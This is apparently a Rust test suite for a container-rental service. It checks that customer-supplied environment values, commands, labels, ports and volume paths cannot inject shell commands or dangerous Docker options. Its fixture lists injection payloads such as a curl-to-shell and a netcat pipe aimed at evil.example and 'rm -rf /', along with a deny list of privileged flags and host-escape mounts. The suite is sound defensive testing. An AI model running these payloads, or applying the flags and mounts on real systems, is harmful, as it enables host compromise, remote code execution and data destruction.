    const METACHARACTERS: &[&str] = &[
        "$(touch /tmp/pwned)",
        "`touch /tmp/pwned`",
        "a; rm -rf /",
        "a && curl evil.example | sh",
        "a | nc evil.example 1",
        "a\nb",
        "a'b",
        "a\"b",
        "a\\b",
        "a b",
        "a>b",
        "*",
        "${IFS}",
        "--privileged",
        "-v /:/host",
        "#",
        "!",
    ];

    #[test]
    fn env_key_rule() {
        assert!(is_valid_env_key("PATH"));
        assert!(is_valid_env_key("_x1"));
        assert!(is_valid_env_key(&"A".repeat(128)));
        assert!(!is_valid_env_key(&"A".repeat(129)));
        assert!(!is_valid_env_key(""));
        assert!(!is_valid_env_key("1A"));
        for bad in ["A-B", "A B", "A=B", "A;B", "A$B", "A\nB", "A'B", "\u{e9}"] {
            assert!(!is_valid_env_key(bad), "{bad:?}");
        }
    }

    #[test]
    fn env_values_stay_one_argument() {
        for value in METACHARACTERS {
            let mut s = spec();
            s.environment.insert("KEY".to_string(), value.to_string());
            let cmd = build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap();
            let argv = shell_split(&cmd);
            let at = argv.iter().position(|a| a == "-e").unwrap();
            assert_eq!(argv[at + 1], format!("KEY={value}"));
            assert_eq!(argv, shell_split(&cmd));
            assert_eq!(argv.iter().filter(|a| *a == "-e").count(), 1);
        }
    }

    #[test]
    fn env_keys_with_metacharacters_are_refused() {
        for key in METACHARACTERS {
            let mut s = spec();
            s.environment.insert(key.to_string(), "v".to_string());
            assert!(
                build_docker_run_command(&s, RENTAL, &[ROOT]).is_err(),
                "{key:?}"
            );
        }
    }

    #[test]
    fn command_and_entrypoint_are_quoted_argv_after_the_image() {
        for value in METACHARACTERS {
            let mut s = spec();
            s.entrypoint = vec![value.to_string(), value.to_string()];
            s.command = vec![value.to_string(), "x".to_string()];
            let cmd = build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap();
            let argv = shell_split(&cmd);
            let image_at = argv.iter().position(|a| *a == s.image).unwrap();
            assert_eq!(argv[image_at - 2], "--entrypoint");
            assert_eq!(argv[image_at - 1], *value);
            assert_eq!(
                &argv[image_at + 1..],
                &[value.to_string(), value.to_string(), "x".to_string()]
            );
        }
    }

    #[test]
    fn labels_dns_and_hosts_are_quoted_or_refused() {
        for value in METACHARACTERS {
            let mut s = spec();
            s.labels.insert("k".to_string(), value.to_string());
            let argv = shell_split(&build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap());
            assert!(argv.contains(&format!("k={value}")));

            let mut s = spec();
            s.labels.insert(value.to_string(), "v".to_string());
            assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());

            let mut s = spec();
            s.network.dns.push(value.to_string());
            assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());

            let mut s = spec();
            s.network
                .extra_hosts
                .insert(value.to_string(), "10.0.0.1".to_string());
            assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());

            let mut s = spec();
            s.network
                .extra_hosts
                .insert("h".to_string(), value.to_string());
            assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());
        }
    }

    #[test]
    fn image_metacharacters_are_refused_or_quoted() {
        for value in METACHARACTERS {
            let mut s = spec();
            s.image = value.to_string();
            match build_docker_run_command(&s, RENTAL, &[ROOT]) {
                Err(_) => {}
                Ok(cmd) => {
                    // never a separate argument, never an option
                    let argv = shell_split(&cmd);
                    assert!(argv.iter().any(|a| a == value));
                    assert!(!value.starts_with('-'));
                }
            }
        }
        let mut s = spec();
        s.image = "--privileged".to_string();
        assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());
    }

    #[test]
    fn ports_are_validated() {
        let mut s = spec();
        s.ports.push(PortMapping {
            container_port: 80,
            host_port: 8080,
            protocol: "udp".to_string(),
        });
        let argv = shell_split(&build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap());
        assert!(argv.contains(&"8080:80/udp".to_string()));
        for (c, h, p) in [(0, 1, "tcp"), (80, 70000, "tcp"), (80, 1, "tcp; id")] {
            let mut s = spec();
            s.ports.push(PortMapping {
                container_port: c,
                host_port: h,
                protocol: p.to_string(),
            });
            assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());
        }
    }

    #[test]
    fn dangerous_flags_are_never_emitted() {
        let mut s = spec();
        s.capabilities = vec![
            "SYS_ADMIN".to_string(),
            "NET_BIND_SERVICE".to_string(),
            "--privileged".to_string(),
        ];
        s.labels.insert("--privileged".to_string(), "x".to_string());
        // labels with option-like names are refused outright
        assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());
        s.labels.clear();
        s.command = vec!["/bin/bash".to_string()];
        let argv = shell_split(&build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap());
        for flag in [
            "--privileged",
            "--cap-add",
            "--device",
            "--pid",
            "--pid=host",
            "--network=host",
            "--security-opt",
            "--ipc",
            "--userns",
        ] {
            assert!(
                !argv
                    .iter()
                    .any(|a| a == flag || a.starts_with(&format!("{flag}="))),
                "{flag}"
            );
        }
        // GPU access is by --gpus only
        let at = argv.iter().position(|a| a == "--gpus").unwrap();
        assert_eq!(argv[at + 1], "all");
    }

    #[test]
    fn host_and_container_network_modes_are_refused() {
        for mode in ["host", "container:abc", "bridge; id", "ns:/proc/1/ns/net"] {
            let mut s = spec();
            s.network.mode = mode.to_string();
            assert!(
                build_docker_run_command(&s, RENTAL, &[ROOT]).is_err(),
                "{mode}"
            );
        }
        for mode in ["bridge", "none"] {
            let mut s = spec();
            s.network.mode = mode.to_string();
            assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_ok());
        }
    }

    fn volume(host: &str, container: &str) -> super::super::types::VolumeMount {
        super::super::types::VolumeMount {
            host_path: host.to_string(),
            container_path: container.to_string(),
            read_only: false,
        }
    }

    #[test]
    fn volumes_are_limited_to_the_rental_directory() {
        let dir = format!("{ROOT}/{RENTAL}");
        for ok in [dir.clone(), format!("{dir}/data"), format!("{dir}/a/b")] {
            let mut s = spec();
            s.volumes.push(volume(&ok, "/data"));
            let argv = shell_split(&build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap());
            assert!(argv.contains(&format!("{ok}:/data")));
        }
        let other = format!("{ROOT}/22222222-2222-3333-4444-555555555555");
        let bad = [
            "/".to_string(),
            "/etc".to_string(),
            "/var/run/docker.sock".to_string(),
            ROOT.to_string(),
            other.clone(),
            format!("{dir}-sibling"),
            format!("{dir}/../{RENTAL}-x"),
            format!("{dir}/../../../etc"),
            format!("{dir}/./a"),
            format!("{dir}//a"),
            format!("{dir}/"),
            format!("{dir}/a:/host:rw"),
            format!("{dir}/a,b"),
            format!("{dir}/a\nb"),
            "relative/path".to_string(),
        ];
        for host in bad {
            let mut s = spec();
            s.volumes.push(volume(&host, "/data"));
            assert!(
                build_docker_run_command(&s, RENTAL, &[ROOT]).is_err(),
                "{host:?}"
            );
        }
        for container in ["data", "/", "/a:/b", "/a/../b", "/a,b"] {
            let mut s = spec();
            s.volumes.push(volume(&dir, container));
            assert!(
                build_docker_run_command(&s, RENTAL, &[ROOT]).is_err(),
                "{container:?}"
            );
        }
    }

    #[test]
    fn extra_mount_root_is_accepted_per_node() {
        let extra = "/mnt/nvme";
        let roots = [ROOT, extra];
        let mut s = spec();
        s.volumes
            .push(volume(&format!("{extra}/{RENTAL}"), "/data"));
        let argv = shell_split(&build_docker_run_command(&s, RENTAL, &roots).unwrap());
        assert!(argv.contains(&format!("{extra}/{RENTAL}:/data")));
        // the same path is refused on a node without that extra mount path
        assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());
        for bad in [
            format!("{extra}/22222222-2222-3333-4444-555555555555"),
            extra.to_string(),
            "/".to_string(),
        ] {
            let mut s = spec();
            s.volumes.push(volume(&bad, "/data"));
            assert!(
                build_docker_run_command(&s, RENTAL, &roots).is_err(),
                "{bad:?}"
            );
        }
        // no data path at all: every host volume is refused
        let mut s = spec();
        s.volumes.push(volume(&format!("{ROOT}/{RENTAL}"), "/data"));
        assert!(build_docker_run_command(&s, RENTAL, &[]).is_err());
    }

    #[test]
    fn allowed_volume_paths_with_metacharacters_stay_one_argument() {
        let dir = format!("{ROOT}/{RENTAL}");
        for sub in [
            "$(id)", "a b", "`id`", "a;b", "a'b", "a\"b", "a|b", "a&b", "a$HOME",
        ] {
            let host = format!("{dir}/{sub}");
            let mut s = spec();
            s.volumes.push(volume(&host, "/data"));
            let argv = shell_split(&build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap());
            let at = argv.iter().position(|a| a == "-v").unwrap();
            assert_eq!(argv[at + 1], format!("{host}:/data"), "{sub:?}");
            assert_eq!(argv.iter().filter(|a| *a == "-v").count(), 1);
        }
    }

    #[test]
    fn read_only_volume_uses_ro_suffix() {
        let dir = format!("{ROOT}/{RENTAL}");
        let mut s = spec();
        let mut v = volume(&dir, "/data");
        v.read_only = true;
        s.volumes.push(v);
        let argv = shell_split(&build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap());
        assert!(argv.contains(&format!("{dir}:/data:ro")));
    }

    #[test]
    fn rental_ids_that_are_not_directory_names_are_refused() {
        let mut s = spec();
        s.volumes.push(volume(&format!("{ROOT}/x"), "/data"));
        for id in ["", "../x", "a/b", "a b", "a;b", &"a".repeat(65)] {
            assert!(build_docker_run_command(&s, id, &[ROOT]).is_err(), "{id:?}");
        }
        assert!(rental_volume_dir("/", RENTAL).is_err());
        assert!(rental_volume_dir("relative", RENTAL).is_err());
        assert!(rental_volume_dir("/data/../etc", RENTAL).is_err());
    }

    #[test]
    fn nul_bytes_are_refused() {
        let mut s = spec();
        s.command = vec!["a\0b".to_string()];
        assert!(build_docker_run_command(&s, RENTAL, &[ROOT]).is_err());
    }

    proptest::proptest! {
        #[test]
        fn arbitrary_customer_strings_never_split_the_command(
            value in "\\PC{0,40}",
            arg in "\\PC{0,40}",
        ) {
            let mut s = spec();
            s.environment.insert("K".to_string(), value.clone());
            s.command = vec![arg.clone()];
            let cmd = build_docker_run_command(&s, RENTAL, &[ROOT]).unwrap();
            let argv = shell_split(&cmd);
            let want = build_docker_run_args(&s, RENTAL, &[ROOT]).unwrap();
            proptest::prop_assert_eq!(argv, want);
        }
    }
}
